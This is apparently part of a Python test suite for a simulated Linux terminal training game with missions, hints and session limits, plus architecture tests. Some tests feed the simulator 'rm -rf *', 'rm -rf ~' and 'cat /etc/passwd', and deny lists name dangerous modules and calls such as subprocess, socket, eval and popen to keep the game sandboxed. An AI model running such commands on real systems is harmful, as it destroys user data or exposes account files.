        return self.tela("missao", {"id": missao_id})

    def executar(self, tela, comando):
        return self.tela("executar", {"s": self.chave(tela)}, {"comando": comando})

    def terminal(self, tela):
        """O bloco do terminal: o texto que termina no prompt."""
        return [b["texto"] for b in tela["blocos"] if b["t"] == "texto" and "aluno@treino:" in b["texto"]][-1]

    def test_identidade_e_resumo_da_funcao(self):
        self.assertEqual(celular_tl.ID, "terminal_linux")
        self.assertRegex(celular_tl.ID, r"^[a-z0-9_]+$")
        self.assertEqual(celular_tl.TITULO, "🐧 Praticar terminal Linux")
        self.assertGreaterEqual(len(celular_tl.RESUMO), 25)
        self.assertTrue(celular_tl.RESUMO.endswith("."))
        self.assertNotIn("Novo na", celular_tl.RESUMO + celular_tl.TITULO)
        self.assertIn(str(len(tl.MISSOES)), celular_tl.RESUMO)
        self.assertEqual(celular_tl.abrir()["titulo"], celular_tl.TITULO)

    def test_a_lista_mostra_o_aviso_o_contador_e_as_20_missoes_por_nivel(self):
        tela = self.tela()
        self.assertIn(tl.AVISO, self.textos(tela))
        self.assertIn("0 de 20 missões cumpridas · 0 de 60 estrelas", self.textos(tela))
        self.assertEqual([b["texto"] for b in tela["blocos"] if b["t"] == "secao"], list(tl.NOMES_DOS_NIVEIS.values()))
        itens = self.itens(tela)
        self.assertEqual([(i["rotulo"], i["acao"], i["dados"]) for i in itens], [(f"☆☆☆ {m.titulo}", "missao", {"id": m.id}) for m in tl.MISSOES])
        self.assertFalse(tela["manter"])
        tl.registrar("onde_estou", 2)
        tl.registrar("listar", 1)
        nova = self.tela()
        self.assertIn("2 de 20 missões cumpridas · 3 de 60 estrelas", self.textos(nova))
        self.assertEqual([i["rotulo"] for i in self.itens(nova)][:2], ["★★☆ Onde estou?", "★☆☆ O que tem aqui?"])

    def test_abrir_uma_missao_mostra_historia_objetivo_campo_botoes_e_o_prompt(self):
        m = tl.missao("copiar")
        tela = self.abrir_missao("copiar")
        textos = self.textos(tela)
        for esperado in (m.titulo, m.historia, "🎯 Objetivo: " + m.objetivo, tl.NOMES_DOS_NIVEIS[m.nivel]):
            self.assertIn(esperado, textos)
        botoes = [(b["rotulo"], b["acao"], b["dados"]) for b in tela["blocos"] if b["t"] == "botao"]
        self.assertEqual(botoes, [("← Missões", "abrir", {})])
        campos = [b for b in tela["blocos"] if b["t"] == "campo"]
        self.assertEqual([(c["nome"], c["valor"]) for c in campos], [("comando", "")])
        chave = self.chave(tela)
        self.assertRegex(chave, r"^[A-Za-z0-9_-]{6,12}$")
        self.assertEqual([(i["rotulo"], i["acao"]) for i in self.itens(tela)],
                         [("▶ Executar", "executar"), ("💡 Dica", "dica"), ("👁 Solução", "solucao"), ("🔄 Recomeçar", "recomecar")])
        self.assertEqual(self.terminal(tela), "aluno@treino:~$ ")
        self.assertIn("fonte do celular não tem largura fixa", textos)
        self.assertFalse(tela["manter"])

    def test_executar_mostra_o_que_o_terminal_respondeu_e_mantem_a_posicao_da_pagina(self):
        tela = self.abrir_missao("listar")
        depois = self.executar(tela, "ls logs")
        self.assertTrue(depois["manter"])
        self.assertEqual(self.terminal(depois), "aluno@treino:~$ ls logs\nacesso.log\napp.log\nsistema.log\naluno@treino:~$ ")
        self.assertEqual(self.avisos(depois), [])
        depois = self.executar(depois, "cd logs")
        self.assertTrue(self.terminal(depois).endswith("aluno@treino:~/logs$ "))
        self.assertEqual([b["valor"] for b in depois["blocos"] if b["t"] == "campo"], [""])  # O campo volta vazio para o próximo comando

    def test_acertar_mostra_as_estrelas_grava_e_oferece_a_proxima(self):
        tela = self.abrir_missao("onde_estou")
        depois = self.executar(tela, "pwd")
        self.assertEqual(self.avisos(depois), [("🎉 Missão cumprida! ★★★", True)])
        self.assertEqual(tl.estrelas_de("onde_estou"), 3)
        proxima = [i for i in self.itens(depois) if i["acao"] == "missao"]
        self.assertEqual([(i["rotulo"], i["dados"]) for i in proxima], [("➡ Próxima: O que tem aqui?", {"id": "listar"})])
        seguinte = self.tela("missao", proxima[0]["dados"])
        self.assertEqual([b["texto"] for b in seguinte["blocos"] if b["t"] == "secao"][0], "O que tem aqui? (Nível 1 · Navegar)")
        outra_vez = self.executar(depois, "pwd")
        self.assertEqual(len(self.avisos(outra_vez)), 0)  # A faixa de acerto aparece uma vez só
        self.assertEqual(len([i for i in self.itens(outra_vez) if i["acao"] == "missao"]), 1)  # Mas a opção da próxima fica

    def test_errar_nao_diz_que_acertou(self):
        tela = self.abrir_missao("onde_estou")
        depois = self.executar(tela, "ls")
        self.assertEqual(self.avisos(depois), [])
        self.assertEqual(tl.estrelas_de("onde_estou"), 0)

    def test_campo_vazio_ou_estranho_pede_um_comando(self):
        tela = self.abrir_missao("onde_estou")
        chave = self.chave(tela)
        for campos in ({}, {"comando": ""}, {"comando": "   "}, {"comando": 5}, {"comando": None}, {"comando": ["pwd"]}, {"outro": "pwd"}):
            depois = self.tela("executar", {"s": chave}, campos)
            self.assertEqual(self.avisos(depois), [("Digite um comando no campo e toque em Executar.", False)], campos)
        self.assertEqual(self.terminal(depois), "aluno@treino:~$ ")

    def test_dicas_uma_por_toque_e_a_ultima_repete(self):
        m = tl.missao("onde_estou")
        tela = self.abrir_missao("onde_estou")
        chave = self.chave(tela)
        for n in (1, 2, 3, 3):
            depois = self.tela("dica", {"s": chave})
            self.assertEqual(self.avisos(depois), [(f"💡 Dica {n} de 3: {m.dicas[n - 1]}", True)])
            self.assertTrue(depois["manter"])
        self.assertEqual(self.avisos(self.executar(depois, "pwd")), [("🎉 Missão cumprida! ★☆☆", True)])

    def test_solucao_pede_confirmacao_antes_de_mostrar(self):
        tela = self.abrir_missao("copia_de_seguranca")
        chave = self.chave(tela)
        confirmar = self.tela("solucao", {"s": chave})
        self.assertNotIn("cp -r documentos backup", self.textos(confirmar))
        self.assertEqual(self.copias(confirmar), [])
        self.assertEqual([i["acao"] for i in self.itens(confirmar)][2], "solucao_ok")
        self.assertEqual(self.avisos(confirmar)[0][1], False)
        mostrou = self.tela("solucao_ok", {"s": chave})
        self.assertEqual(self.copias(mostrou), ["cp -r documentos backup"])
        self.assertIn("cp -r documentos backup", self.textos(mostrou))
        self.assertEqual([i["acao"] for i in self.itens(mostrou)][2], "solucao")  # Voltou a pedir a confirmação
        depois = self.executar(mostrou, "cp -r documentos backup")
        self.assertEqual(self.avisos(depois), [("🎉 Missão cumprida! ★☆☆", True)])
        self.assertEqual(tl.estrelas_de("copia_de_seguranca"), 1)

    def test_recomecar_limpa_o_terminal_e_guarda_as_dicas(self):
        tela = self.abrir_missao("onde_estou")
        chave = self.chave(tela)
        self.tela("dica", {"s": chave})
        self.executar(tela, "rm -rf *")
        depois = self.tela("recomecar", {"s": chave})
        self.assertEqual(self.terminal(depois), "aluno@treino:~$ ")
        self.assertIn("Recomeçou", self.textos(depois))
        self.assertEqual(self.avisos(self.executar(depois, "pwd")), [("🎉 Missão cumprida! ★★☆", True)])

    def test_reabrir_a_missao_continua_na_mesma_sessao(self):
        tela = self.abrir_missao("listar")
        self.executar(tela, "cd logs")
        outra = self.abrir_missao("listar")
        self.assertEqual(self.chave(outra), self.chave(tela))
        self.assertTrue(self.terminal(outra).endswith("aluno@treino:~/logs$ "))
        self.assertNotEqual(self.chave(self.abrir_missao("copiar")), self.chave(tela))

    def test_no_maximo_8_sessoes_e_a_menos_usada_sai(self):
        ids = [m.id for m in tl.MISSOES[:9]]
        chaves = {}
        for missao_id in ids[:8]:
            chaves[missao_id] = self.chave(self.abrir_missao(missao_id))
        self.assertEqual(len(celular_tl._sessoes), 8)
        self.tela("dica", {"s": chaves[ids[0]]})  # Usou a primeira: ela passa a ser a mais nova
        chaves[ids[8]] = self.chave(self.abrir_missao(ids[8]))
        self.assertEqual(len(celular_tl._sessoes), 8)
        sumiu = self.tela("dica", {"s": chaves[ids[1]]})
        self.assertEqual(self.avisos(sumiu)[0], ("Essa sessão acabou (o app foi reaberto ou muitas missões foram abertas). Escolha a missão de novo.", False))
        self.assertEqual(len(self.itens(sumiu)), 20)  # Volta para a lista de missões
        self.assertTrue(self.avisos(self.tela("dica", {"s": chaves[ids[0]]}))[0][0].startswith("💡 Dica"))  # A usada por último sobreviveu
        self.assertEqual(len(celular_tl._sessoes), 8)

    def test_chave_de_sessao_que_nao_existe_mais_so_avisa(self):
        for acao in ("executar", "dica", "solucao", "solucao_ok", "recomecar"):
            tela = self.tela(acao, {"s": "AbCdEf12"}, {"comando": "rm -rf ~"})
            self.assertEqual(self.avisos(tela)[0][1], False, acao)
            self.assertEqual(len(self.itens(tela)), 20)
        self.assertEqual(len(celular_tl._sessoes), 0)

    def test_dado_impossivel_vira_erro_e_nao_cria_sessao(self):
        ruins = [("missao", {}), ("missao", {"id": "nada"}), ("missao", {"id": 5}), ("missao", {"id": None}), ("missao", {"id": ["copiar"]}), ("missao", {"id": "COPIAR"}),
                 ("executar", {}), ("executar", {"s": 5}), ("executar", {"s": None}), ("executar", {"s": "../../etc"}), ("executar", {"s": "a"}), ("executar", {"s": "a" * 40}),
                 ("executar", {"s": "abc def1"}), ("dica", {"s": ["AbCdEf12"]}), ("solucao_ok", {"s": {"x": 1}}), ("recomecar", {"s": "AbCdEf12\n"})]
        for acao, dados in ruins:
            with self.subTest(acao=acao, dados=dados):
                with self.assertRaises(ValueError):
                    celular_tl.agir(acao, dados, {"comando": "pwd"})
        self.assertEqual(len(celular_tl._sessoes), 0)

    def test_acao_que_nao_e_do_terminal_volta_para_a_lista(self):
        for acao in ("abrir", "nada", "buscar", "x"):
            self.assertEqual(len(self.itens(self.tela(acao))), 20)

    def test_toda_tela_passa_pela_conferencia_do_motor_e_cabe_nos_limites(self):
        s = self.abrir_missao("ips_diferentes")
        chave = self.chave(s)
        telas = [self.tela(), s]
        for comando in ("cat logs/acesso.log", "cat logs/acesso.log logs/acesso.log logs/acesso.log", "ls -la /", "cat /etc/passwd", "ls -l logs"):
            telas.append(self.tela("executar", {"s": chave}, {"comando": comando}))
        telas += [self.tela(a, {"s": chave}) for a in ("dica", "solucao", "solucao_ok", "recomecar")]
        for tela in telas:
            self.assertLessEqual(len(tela["blocos"]), celular.MAX_BLOCOS)
            for b in tela["blocos"]:
                if b["t"] in ("texto", "aviso", "secao"):
                    self.assertLessEqual(len(b["texto"]), celular.MAX_TEXTO)
        for _ in range(30):  # Linhas compridas: o terminal da tela é cortado por tamanho, pelas linhas mais antigas, e continua terminando no prompt
            tela = self.tela("executar", {"s": chave}, {"comando": "echo " + "x" * 290})
        texto_do_terminal = self.terminal(tela)
        self.assertLess(len(texto_do_terminal), celular.MAX_TEXTO)
        self.assertGreater(len(texto_do_terminal), 4000)
        self.assertTrue(texto_do_terminal.endswith("aluno@treino:~$ "))

    def test_a_tela_so_mostra_as_ultimas_25_linhas(self):
        tela = self.abrir_missao("onde_estou")
        for k in range(40):
            tela = self.executar(tela, f"echo l{k}")
        linhas = self.terminal(tela).split("\n")
        self.assertEqual((len(linhas), linhas[-2], linhas[-1]), (26, "l39", "aluno@treino:~$ "))

    def test_pelo_motor_do_celular(self):
        with mock.patch.object(celular, "funcoes", return_value=[celular_tl]):
            lista = celular.agir("terminal_linux")
            self.assertEqual(lista["titulo"], celular_tl.TITULO)
            self.assertEqual(celular.agir("terminal_linux", "abrir"), lista)
            tela = celular.agir("terminal_linux", "missao", {"id": "listar"})
            chave = self.chave(tela)
            depois = celular.agir("terminal_linux", "executar", {"s": chave}, {"comando": "ls -l", "campo_a_mais": "x", "outro": 5})
            self.assertEqual(self.avisos(depois), [("🎉 Missão cumprida! ★★★", True)])
            sem_texto = celular.agir("terminal_linux", "executar", {"s": chave}, {"comando": 5})  # O motor tira o que não é texto: sobra o campo vazio
            self.assertEqual(self.avisos(sem_texto), [("Digite um comando no campo e toque em Executar.", False)])
            with self.assertRaises(ValueError):
                celular.agir("terminal_linux", "missao", {"id": "nada"})
            with self.assertRaises(ValueError):
                celular.agir("terminal_linux", "executar", {"s": "x" * 2000}, {})

    def test_varios_toques_ao_mesmo_tempo_nao_quebram_as_sessoes(self):
        erros = []

        def trabalho(numero):
            try:
                for k in range(30):
                    m = tl.MISSOES[(numero * 3 + k) % len(tl.MISSOES)]
                    tela = celular.validar(celular_tl.agir("missao", {"id": m.id}, {}))
                    chaves = {i["dados"]["s"] for b in tela["blocos"] if b["t"] == "opcoes" for i in b["itens"] if "s" in i["dados"]}
                    for chave in chaves:
                        celular.validar(celular_tl.agir("executar", {"s": chave}, {"comando": "ls"}))
                        celular.validar(celular_tl.agir("dica", {"s": chave}, {}))
            except Exception as erro:
                erros.append(repr(erro))
        threads = [threading.Thread(target=trabalho, args=(n,)) for n in range(4)]
        for t in threads:
            t.start()
        for t in threads:
            t.join(60)
        self.assertEqual(erros, [])
        self.assertLessEqual(len(celular_tl._sessoes), celular_tl.MAX_SESSOES)

    def test_jogada_inteira_pelo_celular(self):
        total = 0
        for m in tl.MISSOES:
            tela = self.abrir_missao(m.id)
            for linha in m.solucoes[0]:
                tela = self.executar(tela, linha)
            self.assertEqual(self.avisos(tela), [("🎉 Missão cumprida! ★★★", True)], m.id)
            total += 3
        self.assertEqual((tl.resolvidas(), tl.total_de_estrelas()), (20, total))
        self.assertIn("20 de 20 missões cumpridas · 60 de 60 estrelas", self.textos(self.tela()))
        self.assertLessEqual(len(celular_tl._sessoes), 8)


class TestArquitetura(SemBanco):
    def arvore(self, nome):
        return ast.parse(fonte(nome))

    def imports(self, nome):
        nomes = set()
        for item in ast.walk(self.arvore(nome)):
            if isinstance(item, ast.Import):
                nomes |= {a.name for a in item.names}
            elif isinstance(item, ast.ImportFrom) and item.module:
                nomes.add(("modules." if item.level == 1 else "") + item.module)
        return nomes

    def test_so_importa_o_que_precisa_e_nada_que_toque_no_computador(self):
        perigosos = {"os", "subprocess", "shutil", "pathlib", "socket", "ctypes", "glob", "tempfile", "io", "sys", "importlib", "builtins", "pickle", "marshal", "shelve",
                     "sqlite3", "urllib", "http", "ftplib", "multiprocessing", "signal", "runpy", "code", "webbrowser", "select", "mmap", "winreg", "msvcrt", "tkinter"}
        permitidos = {"terminal_linux": {"re", "collections", "modules.candidaturas"},
                      "celular_terminal_linux": {"re", "secrets", "threading", "collections", "modules.celular_telas", "modules.terminal_linux"},
                      "terminal_linux_gui": {"customtkinter", "modules.terminal_linux", "modules.ui_tema"}}
        for nome in MEUS_MODULOS:
            achados = self.imports(nome)
            self.assertEqual({i.split(".")[0] for i in achados} & perigosos, set(), nome)
            self.assertLessEqual(achados, permitidos[nome], nome)

    def test_nenhuma_chamada_que_abra_arquivo_ou_rode_texto_digitado(self):
        proibidas = {"open", "eval", "exec", "compile", "__import__", "getattr", "setattr", "delattr", "input", "breakpoint", "globals", "locals", "vars", "exit", "quit"}
        atributos = {"compile", "eval", "exec", "system", "popen", "startfile", "Popen", "check_output", "check_call", "unlink", "remove", "rmdir", "rmtree", "mkdir",
                     "makedirs", "listdir", "scandir", "walk", "read_text", "write_text", "chmod", "kill"}
        for nome in MEUS_MODULOS:
            for item in ast.walk(self.arvore(nome)):
                if isinstance(item, ast.Name):
                    self.assertNotIn(item.id, proibidas, (nome, item.lineno))
                    self.assertTrue(not item.id.startswith("__") or item.id == "__slots__", (nome, item.id))
                elif isinstance(item, ast.Attribute):
                    self.assertNotIn(item.attr, atributos, (nome, item.lineno))
                    self.assertTrue(not item.attr.startswith("__") or item.attr == "__init__", (nome, item.attr))

    def test_logica_e_celular_sem_janela_tela_sem_navegador_e_ninguem_com_ia(self):
        for nome in ("terminal_linux", "celular_terminal_linux"):
            self.assertEqual([i for i in self.imports(nome) if i.split(".")[0] in ("tkinter", "customtkinter") or i.endswith("_gui")], [], nome)
        self.assertEqual([i for i in self.imports("terminal_linux_gui") if i.startswith("selenium")], [])
        for nome in MEUS_MODULOS:
            self.assertEqual(self.imports(nome) & {"modules.gemini_api", "modules.claude_api", "modules.ia_cliente"}, set(), nome)
            self.assertTrue(ast.get_docstring(self.arvore(nome)), nome)

    def test_abrir_so_pede_a_janela_principal(self):
        inspect.signature(tl_gui.abrir).bind(None)  # É o que a aba Novas funções exige de toda função
        with self.assertRaises(TypeError):
            inspect.signature(tl_gui.abrir).bind(None, None)

    def test_o_titulo_nao_repete_o_emoji_de_outra_funcao_da_lista(self):
        titulos = re.findall(r'^\s*\("(\S+) [^"]+", "', fonte("novas_funcoes_gui"), re.M)
        emoji = celular_tl.TITULO.split()[0]
        self.assertEqual(emoji, "🐧")
        self.assertLessEqual(titulos.count(emoji), 1)  # Zero antes de a função entrar na lista e uma (a dela) depois
        outros = [m for m in os.listdir(PASTA_DOS_MODULOS) if m.startswith("celular_") and m.endswith(".py") and m != "celular_terminal_linux.py"]
        for nome in outros:
            achou = re.search(r'^TITULO = "(\S+) ', fonte(nome[:-3]), re.M)
            self.assertTrue(achou is None or achou.group(1) != emoji, nome)  # Nenhum outro adaptador do celular usa o mesmo emoji

    def test_higiene_dos_arquivos_e_dos_textos(self):
        caminhos = [os.path.join("modules", n + ".py") for n in MEUS_MODULOS] + [os.path.join("tests", "test_terminal_linux.py")]
        for caminho in caminhos:
            with open(os.path.join(RAIZ, caminho), encoding="utf-8") as arquivo:
                conteudo = arquivo.read()
            self.assertIsNone(re.search(r"\d{9,}", conteudo), caminho)  # A faxina de privacidade confunde com CPF ou telefone
            self.assertIsNone(re.search(r"\b5\.0\.\d+\b", conteudo), caminho)  # Nenhum número de versão do app
            self.assertIsNone(re.search(r"[\w.+-]+@[\w-]+\.[\w.-]+", conteudo), caminho)  # Nem e-mail
            self.assertIsNone(re.search(r"[A-Za-z]:\\+Users", conteudo), caminho)
            for ip in re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", conteudo):
                self.assertRegex(ip, r"^(192\.0\.2|198\.51\.100|203\.0\.113)\.\d{1,3}$", f"{caminho}: {ip}")  # Só endereços reservados para exemplos
            self.assertNotIn("\r", conteudo, caminho)
        refs = faxina.carregar_referencias(RAIZ, com_dados_locais=False)  # Sem ler nenhum dado do seu PC
        for caminho in caminhos:
            with open(os.path.join(RAIZ, caminho), encoding="utf-8") as arquivo:
                self.assertEqual(faxina.verificar_texto(caminho.replace(os.sep, "/"), arquivo.read(), refs), [], caminho)

    def test_textos_que_o_aluno_le_nao_falam_de_chave_senha_nem_pessoas_reais(self):
        proibidas = ("sen" + "ha", "pass" + "word", "tok" + "en", "sec" + "ret", "api" + "_key", "linked" + "in", "whats" + "app", "gem" + "ini")
        textos = [tl.AVISO, tl.texto_de_ajuda(), celular_tl.RESUMO, celular_tl.TITULO, *tl._ARQUIVOS.values(), *tl.NOMES_DOS_NIVEIS.values()]
        textos += [x for m in tl.MISSOES for x in (m.titulo, m.historia, m.objetivo, *m.dicas, *[l for sol in m.solucoes for l in sol])]
        for t in textos:
            for palavra in proibidas:
                self.assertNotIn(palavra, t.lower(), t[:60])

    def test_a_tela_diz_que_e_treino_sem_ia_e_sem_internet(self):
        self.assertIn("nada aqui roda no seu computador", tl.AVISO)
        self.assertIn("man", tl.AVISO)
        self.assertIn("documentação oficial", tl.AVISO)
        self.assertLessEqual(len(tl.AVISO), 200)


if __name__ == "__main__":
    unittest.main()
